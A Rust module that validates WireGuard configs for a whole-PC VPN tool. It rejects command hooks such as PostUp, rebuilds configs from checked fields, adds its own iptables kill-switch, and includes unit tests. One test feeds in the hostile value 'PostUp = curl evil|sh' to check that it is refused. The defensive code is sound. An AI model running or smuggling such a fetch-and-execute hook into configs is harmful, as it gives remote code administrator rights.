//! WireGuard config handling for the whole-PC VPN.  A browser cannot create a VPN adapter, so SPS writes a *checked* config
//! and asks the official WireGuard program to run it (Windows: wireguard.exe service, Linux/macOS: wg-quick).
//!
//! Security rule: a .conf from the internet may contain `PostUp = <any command>`, which wg-quick / WireGuard run with administrator
//! rights.  `parse()` therefore REFUSES PreUp/PostUp/PreDown/PostDown/SaveConfig, and `render()` rebuilds the file from the parsed
//! fields only (unknown keys are dropped).  The only commands that can end up in the file are the kill-switch lines SPS generates itself.
use std::net::IpAddr;

pub const TUNNEL: &str = "spsvpn";

#[derive(Default, Debug, Clone)]
pub struct Peer { pub public_key: String, pub preshared_key: String, pub endpoint: String, pub allowed_ips: Vec<String>, pub keepalive: u16 }
#[derive(Default, Debug, Clone)]
pub struct Conf { pub private_key: String, pub addresses: Vec<String>, pub dns: Vec<String>, pub mtu: u16, pub listen_port: u16, pub peers: Vec<Peer> }

fn b64_val(c: u8) -> Option<u8> {
    match c { b'A'..=b'Z' => Some(c - b'A'), b'a'..=b'z' => Some(c - b'a' + 26), b'0'..=b'9' => Some(c - b'0' + 52), b'+' => Some(62), b'/' => Some(63), _ => None }
}
/// A WireGuard key is 32 bytes in standard base64 (44 characters, ending in "=").
pub fn valid_key(k: &str) -> bool {
    let b = k.as_bytes();
    if b.len() != 44 || b[43] != b'=' { return false; }
    let mut bits = 0u32; let mut n = 0u32; let mut bytes = 0;
    for &c in &b[..43] { match b64_val(c) { Some(v) => { bits = (bits << 6) | v as u32; n += 6; if n >= 8 { n -= 8; bytes += 1; bits &= (1 << n) - 1; } } None => return false } }
    bytes == 32 && bits == 0     // last character must not carry stray bits
}
fn valid_cidr(s: &str) -> bool {
    let (ip, len) = match s.split_once('/') { Some((a, b)) => (a, Some(b)), None => (s, None) };
    match ip.trim().parse::<IpAddr>() {
        Ok(a) => match len { None => true, Some(l) => l.trim().parse::<u8>().map(|n| n <= if a.is_ipv4() { 32 } else { 128 }).unwrap_or(false) },
        Err(_) => false,
    }
}
fn valid_endpoint(e: &str) -> bool {
    let (h, p) = if let Some(r) = e.strip_prefix('[') { match r.split_once("]:") { Some(x) => x, None => return false } } else { match e.rsplit_once(':') { Some(x) => x, None => return false } };
    p.parse::<u16>().map(|n| n > 0).unwrap_or(false) && !h.is_empty() && h.len() <= 253
        && (h.parse::<IpAddr>().is_ok() || h.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-'))
}
fn list(v: &str) -> Vec<String> { v.split(',').map(|x| x.trim().to_string()).filter(|x| !x.is_empty()).collect() }

pub fn parse(text: &str) -> Result<Conf, String> {
    let mut c = Conf::default();
    let mut section = String::new();
    let mut have_iface = false;
    let mut peer: Option<Peer> = None;
    for (n, raw) in text.lines().enumerate() {
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.is_empty() { continue; }
        if line.starts_with('[') {
            if let Some(p) = peer.take() { c.peers.push(p); }
            section = line.trim_matches(|ch| ch == '[' || ch == ']').to_ascii_lowercase();
            match section.as_str() { "interface" => have_iface = true, "peer" => peer = Some(Peer::default()), _ => return Err(format!("line {}: unknown section {}", n + 1, line)) }
            continue;
        }
        let (k, v) = match line.split_once('=') { Some((k, v)) => (k.trim().to_ascii_lowercase(), v.trim()), None => return Err(format!("line {}: expected key = value", n + 1)) };
        if matches!(k.as_str(), "preup" | "postup" | "predown" | "postdown" | "saveconfig") {
            return Err(format!("line {}: '{}' is refused - it would run commands with administrator rights. Remove that line.", n + 1, k));
        }
        match (section.as_str(), k.as_str()) {
            ("interface", "privatekey") => { if !valid_key(v) { return Err("PrivateKey is not a valid WireGuard key".into()); } c.private_key = v.into(); }
            ("interface", "address") => { for a in list(v) { if !valid_cidr(&a) { return Err(format!("bad Address: {}", a)); } c.addresses.push(a); } }
            ("interface", "dns") => { for a in list(v) { if a.parse::<IpAddr>().is_err() && !a.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-') { return Err(format!("bad DNS: {}", a)); } c.dns.push(a); } }
            ("interface", "mtu") => { c.mtu = v.parse().map_err(|_| "bad MTU")?; if c.mtu != 0 && !(576..=9000).contains(&c.mtu) { return Err("MTU must be 576-9000".into()); } }
            ("interface", "listenport") => { c.listen_port = v.parse().map_err(|_| "bad ListenPort")?; }
            ("interface", "table" | "fwmark") => {}
            ("peer", key) => {
                let p = peer.as_mut().ok_or("peer data before [Peer]")?;
                match key {
                    "publickey" => { if !valid_key(v) { return Err("PublicKey is not a valid WireGuard key".into()); } p.public_key = v.into(); }
                    "presharedkey" => { if !valid_key(v) { return Err("PresharedKey is not a valid WireGuard key".into()); } p.preshared_key = v.into(); }
                    "endpoint" => { if !valid_endpoint(v) { return Err(format!("bad Endpoint: {}", v)); } p.endpoint = v.into(); }
                    "allowedips" => { for a in list(v) { if !valid_cidr(&a) { return Err(format!("bad AllowedIPs entry: {}", a)); } p.allowed_ips.push(a); } }
                    "persistentkeepalive" => { p.keepalive = if v == "off" { 0 } else { v.parse().map_err(|_| "bad PersistentKeepalive")? }; }
                    _ => {}
                }
            }
            _ => {}
        }
    }
    if let Some(p) = peer.take() { c.peers.push(p); }
    if !have_iface { return Err("no [Interface] section - this is not a WireGuard config".into()); }
    if c.private_key.is_empty() { return Err("missing PrivateKey".into()); }
    if c.addresses.is_empty() { return Err("missing Address".into()); }
    if c.peers.is_empty() { return Err("missing [Peer]".into()); }
    for (i, p) in c.peers.iter().enumerate() {
        if p.public_key.is_empty() { return Err(format!("peer {}: missing PublicKey", i + 1)); }
        if p.allowed_ips.is_empty() { return Err(format!("peer {}: missing AllowedIPs", i + 1)); }
    }
    Ok(c)
}

impl Conf {
    pub fn full_tunnel(&self) -> bool { self.peers.iter().any(|p| p.allowed_ips.iter().any(|a| a == "0.0.0.0/0" || a == "::/0")) }
    pub fn endpoints(&self) -> Vec<String> { self.peers.iter().filter(|p| !p.endpoint.is_empty()).map(|p| p.endpoint.clone()).collect() }
    pub fn warnings(&self) -> Vec<String> {
        let mut w = Vec::new();
        if self.full_tunnel() && self.dns.is_empty() { w.push("No DNS line: with a full tunnel your DNS requests may still go to your normal provider (DNS leak). Add the DNS address your VPN gave you.".to_string()); }
        if !self.full_tunnel() { w.push("AllowedIPs does not contain 0.0.0.0/0: only some traffic goes through the VPN, so this is NOT whole-PC protection.".to_string()); }
        if self.peers.iter().any(|p| p.endpoint.is_empty()) { w.push("A peer has no Endpoint: this device can only wait for connections.".to_string()); }
        w
    }
    /// Rebuilds the file from the checked fields only.  `kill_switch` adds SPS's own firewall lines (Linux wg-quick); Windows WireGuard
    /// already blocks traffic outside the tunnel when AllowedIPs is 0.0.0.0/0, and macOS has no portable equivalent.
    pub fn render(&self, kill_switch: bool, os: &str) -> String {
        let mut s = String::from("[Interface]\n");
        s += &format!("PrivateKey = {}\nAddress = {}\n", self.private_key, self.addresses.join(", "));
        if !self.dns.is_empty() { s += &format!("DNS = {}\n", self.dns.join(", ")); }
        if self.mtu != 0 { s += &format!("MTU = {}\n", self.mtu); }
        if self.listen_port != 0 { s += &format!("ListenPort = {}\n", self.listen_port); }
        if kill_switch && os == "linux" && self.full_tunnel() {
            // the example from `man wg-quick`: refuse every packet that does not leave through the tunnel (fwmark) and is not local
            s += "PostUp = iptables -I OUTPUT ! -o %i -m mark ! --mark $(wg show %i fwmark) -m addrtype ! --dst-type LOCAL -j REJECT && ip6tables -I OUTPUT ! -o %i -m mark ! --mark $(wg show %i fwmark) -m addrtype ! --dst-type LOCAL -j REJECT\n";
            s += "PreDown = iptables -D OUTPUT ! -o %i -m mark ! --mark $(wg show %i fwmark) -m addrtype ! --dst-type LOCAL -j REJECT && ip6tables -D OUTPUT ! -o %i -m mark ! --mark $(wg show %i fwmark) -m addrtype ! --dst-type LOCAL -j REJECT\n";
        }
        for p in &self.peers {
            s += "\n[Peer]\n";
            s += &format!("PublicKey = {}\n", p.public_key);
            if !p.preshared_key.is_empty() { s += &format!("PresharedKey = {}\n", p.preshared_key); }
            s += &format!("AllowedIPs = {}\n", p.allowed_ips.join(", "));
            if !p.endpoint.is_empty() { s += &format!("Endpoint = {}\n", p.endpoint); }
            if p.keepalive != 0 { s += &format!("PersistentKeepalive = {}\n", p.keepalive); }
        }
        s
    }
    pub fn summary_json(&self) -> String {
        use crate::json::esc;
        let arr = |v: &[String]| format!("[{}]", v.iter().map(|x| esc(x)).collect::<Vec<_>>().join(","));
        let warns = self.warnings();
        format!("{{\"ok\":true,\"addresses\":{},\"dns\":{},\"endpoints\":{},\"peers\":{},\"fullTunnel\":{},\"warnings\":{}}}",
            arr(&self.addresses), arr(&self.dns), arr(&self.endpoints()), self.peers.len(), self.full_tunnel(), arr(&warns))
    }
}

/// `check` for the UI: {"ok":true,...summary} or {"ok":false,"error":...}
pub fn check_json(text: &str) -> String {
    match parse(text) { Ok(c) => c.summary_json(), Err(e) => format!("{{\"ok\":false,\"error\":{}}}", crate::json::esc(&e)) }
}
/// The exact OS command for "up" / "down" as a JSON array of arguments (the C++ side runs it elevated).
pub fn command_json(action: &str, os: &str, conf_path: &str, wireguard_exe: &str) -> String {
    use crate::json::esc;
    let up = action == "up";
    let v: Vec<String> = match os {
        "windows" => { let exe = if wireguard_exe.is_empty() { "wireguard.exe" } else { wireguard_exe }; if up { vec![exe.into(), "/installtunnelservice".into(), conf_path.into()] } else { vec![exe.into(), "/uninstalltunnelservice".into(), TUNNEL.into()] } }
        "macos" => vec!["wg-quick".into(), action.into(), conf_path.into()],
        _ => vec!["pkexec".into(), "wg-quick".into(), action.into(), conf_path.into()],
    };
    format!("[{}]", v.iter().map(|x| esc(x)).collect::<Vec<_>>().join(","))
}

#[cfg(test)]
mod tests {
    use super::*;
    const K1: &str = "YAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    const K2: &str = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";
    fn good() -> String { format!("[Interface]\nPrivateKey = {}\nAddress = 10.0.0.2/32, fd00::2/128\nDNS = 1.1.1.1\n\n[Peer]\nPublicKey = {}\nAllowedIPs = 0.0.0.0/0, ::/0\nEndpoint = vpn.example.com:51820\nPersistentKeepalive = 25\n", K1, K2) }
    #[test]
    fn keys() {
        assert!(valid_key(K1) && valid_key(K2));
        assert!(!valid_key("short=") && !valid_key(&K1.replace('+', "*")) && !valid_key(&K1[..43]));
    }
    #[test]
    fn parses_a_good_config() {
        let c = parse(&good()).unwrap();
        assert!(c.full_tunnel());
        assert_eq!(c.endpoints(), vec!["vpn.example.com:51820"]);
        assert!(c.warnings().is_empty());
        assert!(check_json(&good()).contains("\"fullTunnel\":true"));
    }
    #[test]
    fn refuses_command_injection() {
        for bad in ["PostUp = curl evil|sh", "PreUp = x", "postdown = x", "PreDown=x", "SaveConfig = true"] {
            let t = good().replace("DNS = 1.1.1.1", bad);
            let e = parse(&t).unwrap_err();
            assert!(e.contains("refused"), "{} -> {}", bad, e);
        }
    }
    #[test]
    fn rejects_bad_input() {
        assert!(parse("hello").is_err());
        assert!(parse(&good().replace("10.0.0.2/32", "10.0.0.999/32")).is_err());
        assert!(parse(&good().replace("51820", "0")).is_err());
        assert!(parse(&good().replace("[Peer]", "[Evil]")).is_err());
        assert!(parse(&good().replace(K2, "AAAA")).is_err());
    }
    #[test]
    fn render_drops_unknown_keys_and_adds_only_our_killswitch() {
        let t = format!("{}\nFooBar = 1\n", good());
        let c = parse(&t).unwrap();
        let plain = c.render(false, "linux");
        assert!(!plain.contains("FooBar") && !plain.contains("PostUp"));
        let ks = c.render(true, "linux");
        assert!(ks.contains("PostUp = iptables") && ks.contains("PreDown = iptables"));
        assert!(!c.render(true, "windows").contains("PostUp"));
        assert_eq!(parse(&ks.replace("PostUp", "#x").replace("PreDown", "#y")).unwrap().peers.len(), 1);
    }
    #[test]
    fn warnings_for_leaks() {
        let c = parse(&good().replace("DNS = 1.1.1.1\n", "")).unwrap();
        assert!(c.warnings().iter().any(|w| w.contains("DNS")));
        let c = parse(&good().replace("0.0.0.0/0, ::/0", "10.0.0.0/24")).unwrap();
        assert!(!c.full_tunnel() && c.warnings().iter().any(|w| w.contains("NOT whole-PC")));
    }
    #[test]
    fn commands() {
        assert_eq!(command_json("up", "windows", "C:\\x\\spsvpn.conf", ""), "[\"wireguard.exe\",\"/installtunnelservice\",\"C:\\\\x\\\\spsvpn.conf\"]");
        assert!(command_json("down", "windows", "", "").contains("/uninstalltunnelservice\",\"spsvpn"));
        assert_eq!(command_json("up", "linux", "/t/spsvpn.conf", ""), "[\"pkexec\",\"wg-quick\",\"up\",\"/t/spsvpn.conf\"]");
    }
}
